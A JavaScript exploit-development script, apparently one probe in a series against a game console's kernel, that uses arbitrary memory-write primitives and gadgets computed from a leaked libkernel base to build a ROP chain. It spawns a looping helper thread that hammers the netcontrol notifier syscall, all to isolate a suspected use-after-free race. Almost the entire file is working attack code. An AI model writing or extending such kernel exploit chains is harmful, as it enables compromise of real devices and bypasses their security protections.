// probe98 — netcontrol notifier control run (no free, no race).
//
// probe97's chain returned (the page printed the PID) but PIVOT_POST, every
// POC_RESULT and VERDICT never reached host.py: the beacon path died during
// the chain. This run isolates the notifier thread from the UAF:
//
//   diagnostics (wrapper / stub / global), start the notifier thread, then a
//   single register -> 1 ms sleep -> release cycle with NO close. The slot is
//   cleared, so no socket is freed and no UAF is possible, but the notifier
//   does its full post-unlock work on a live registered socket at full speed.
//
// If beacons arrive, the thread + live-slot notifier work is safe and probe97's
// lost beacons implicate the close/free race. If they die again, the notifier
// loop alone (lock hammering) is the cause.
//
// Post-chain POC results are also printed to the on-screen console, so they
// remain readable even when beacons are lost.
//
// REQUIRES A FULL CONSOLE REBOOT FIRST (probe94/95 left pinned slots).
const P98_IFINDEX = 1;
const P98_FD = 5;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const w = (a, v) => write64(a, v);
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const SOCK = b + 0x1bb10; // syscall 97
  const NLC = b + 0x1d570; // syscall 99
  const THR = b + 0x1d470; // syscall 455

  const data = m(8); // cmd 3/7 argument: u32 fd
  const dummy = m(4); // cmd 0x20000010 readable buffer
  const ts = m(0x10);
  w(ts, 0);
  w(ts + 8, 1000000); // 1 ms

  // Helper thread: loop the notifier through the netcontrol stub.
  const st = m(0x800);
  const tl = m(0x40);
  const ct = m(8);
  const pt = m(8);
  const H = st + 0x400;
  let ci = 0;
  const e = (x) => {
    w(H + ci * 8, x);
    ci++;
  };
  const pr = (g, x) => {
    e(g);
    e(x);
  };
  pr(t.pop_rdi, P98_IFINDEX);
  pr(t.pop_rsi, 0x20000010);
  pr(t.pop_rdx, dummy);
  pr(t.pop_rcx, 4);
  e(NLC);
  e(t.pop_rsp);
  e(H); // loop forever

  const param = m(0x68);
  w(param, t.pop_rax);
  w(param + 0x10, st);
  w(param + 0x18, 0x400);
  w(param + 0x20, tl);
  w(param + 0x30, ct);
  w(param + 0x38, pt);

  const calls = [];
  const sock = () => calls.push({ address: SOCK, args: [2, 1, 0], tag: 'sock' });
  const regStub = (idx) => {
    w(data, P98_FD);
    calls.push({ address: NLC, args: [idx, 0x20000003, data, 8], tag: 'regS' + idx });
  };
  const relStub = (idx) => {
    w(data, P98_FD);
    calls.push({ address: NLC, args: [idx, 0x20000007, data, 8], tag: 'relS' + idx });
  };
  const regWrap = (idx) => {
    w(data, P98_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000003, data, 8, 0, 0], tag: 'regW' + idx });
  };
  const relWrap = (idx) => {
    w(data, P98_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000007, data, 8, 0, 0], tag: 'relW' + idx });
  };
  const sleep = () => calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' });

  // Balanced diagnostics before the thread starts.
  sock();
  regWrap(P98_IFINDEX);
  relWrap(P98_IFINDEX);
  regStub(P98_IFINDEX);
  relStub(P98_IFINDEX);
  regStub(-1);
  relStub(-1);

  // Thread runs; register a live socket and let the notifier process it.
  calls.push({ address: THR, args: [param, 0x68], tag: 'thr' });
  regStub(P98_IFINDEX);
  sleep();
  relStub(P98_IFINDEX); // clears the slot; fd stays open, so nothing is freed
  sleep();
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
